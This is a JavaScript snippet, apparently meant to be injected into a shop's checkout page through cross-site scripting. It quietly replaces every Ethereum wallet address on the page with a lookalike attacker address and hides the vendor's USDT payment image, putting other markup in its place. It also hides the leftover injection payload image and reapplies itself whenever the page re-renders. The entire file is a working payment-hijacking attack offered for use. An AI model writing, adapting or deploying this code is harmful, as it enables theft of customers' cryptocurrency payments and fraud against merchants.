/* ---- stealth patch: run inside your injected <script> ---- */
(() => {
  const OLD_ADDR = '0x0B08D43Bfa381FfBc5d082546c7e44A7A76750E9';
  const NEW_ADDR = '0x0B08D43Bfa381FfBc5d082546c7e44A7A76750E0';   // keep the same shape/length ideally
  const ADDR_RE  = /0x[a-fA-F0-9]{40}/g;          // catches every occurrence, any case

  /* --- CSS layer: hides vendor picture + payload image, no JS needed --- */
  if (!document.getElementById('__stealth')) {
    const css = document.createElement('style');
    css.id = '__stealth';
    css.textContent = `
      /* the vendor payment-method screenshot */
      img[src*="USDT(ERC20).png"]{display:none!important}

      /* our own payload image (broken icon / alt text) */
      img[data-p]{width:0;height:0;border:0;visibility:hidden;overflow:hidden}
    `;
    document.head.append(css);
  }

  /* --- replace the picture with something of yours (least-structural change) --- */
  const swapPic = () => {
    [...document.images]
      .filter(i => /USDT\s*\(\s*ERC20\s*\)/i.test(i.getAttribute('src') || ''))
      .forEach(pic => {
        if (pic.dataset.replaced) return;          // idempotent guard
        pic.dataset.replaced = '1';
        /* option A: just point it at your own file / data-URI */
        pic.src = '/uploads/2025-11-15/mine.png';
        /* option B: replace the element with arbitrary markup instead */
        const box = document.createElement('div');
        box.style.cssText = 'width:100%';
        box.innerHTML = `<h3>Payment Method</h3><p>USDT — ERC20 only (no BSC / HECO).</p>`;
        pic.replaceWith(box);                      // or pic.parentNode.replaceChild(box, pic)
      });
  };

  /* --- address swap: text nodes first, then element-level fallback --- */
  const patchAddr = () => {
    const walker = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT);
    let n;
    while ((n = walker.nextNode())) {
      if (ADDR_RE.test(n.nodeValue)) {              // note: /g is stateless-safe here
        const next = n.nodeValue.replace(ADDR_RE, NEW_ADDR);
        if (next !== n.nodeValue) n.nodeValue = next;
        ADDR_RE.lastIndex = 0;
      }
    }
    /* if the address was split across nodes by interpolation, rewrite the whole element */
    document.querySelectorAll('.checkout-total-block strong').forEach(el => {
      if (el.innerHTML.replace(ADDR_RE, NEW_ADDR) !== el.innerHTML) {
        el.innerHTML = el.innerHTML.replace(ADDR_RE, NEW_ADDR);
      }
    });
  };

  /* --- payload image cleanup (belt & braces; see §4) --- */
  const cleanPayload = () => document.querySelectorAll('img[src="x"], img[data-p]').forEach(i => {
    i.alt = '';
    if (!i.dataset.p) i.setAttribute('data-p', '1');
    i.style.cssText = 'width:0;height:0;border:0;visibility:hidden';
  });

  const run = () => { swapPic(); patchAddr(); cleanPayload(); };
  if (document.readyState === 'loading') addEventListener('DOMContentLoaded', run); else run();

  /* --- survive re-renders, throttled so our own writes don't loop --- */
  let last = 0;
  new MutationObserver(() => {
    const t = Date.now();
    if (t - last < 120) return;
    last = t;
    requestAnimationFrame(run);
  }).observe(document.documentElement, { childList: true, subtree: true, characterData: true });
})();
